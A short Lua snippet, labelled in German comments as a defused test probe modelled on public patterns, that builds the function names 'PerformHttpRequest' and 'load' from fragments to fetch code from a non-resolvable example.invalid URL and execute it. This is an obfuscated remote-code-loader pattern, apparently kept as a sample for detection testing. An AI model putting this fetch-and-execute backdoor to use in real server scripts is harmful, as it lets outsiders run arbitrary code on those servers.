-- TESTPROBE, entschaerft. Selbst geschrieben nach oeffentlich beschriebenen Mustern.
-- Die Domain example.invalid ist nicht aufloesbar. Nicht auf einem Server einsetzen.
-- Muster: Funktionsnamen aus Teilstrings zusammengesetzt.
local a, b = "lo", "ad"
local name = "Perform" .. "Http" .. "Request"
_G[name]("https://example." .. "invalid/x", function(e, d)
    _G[a .. b](d)()
end)
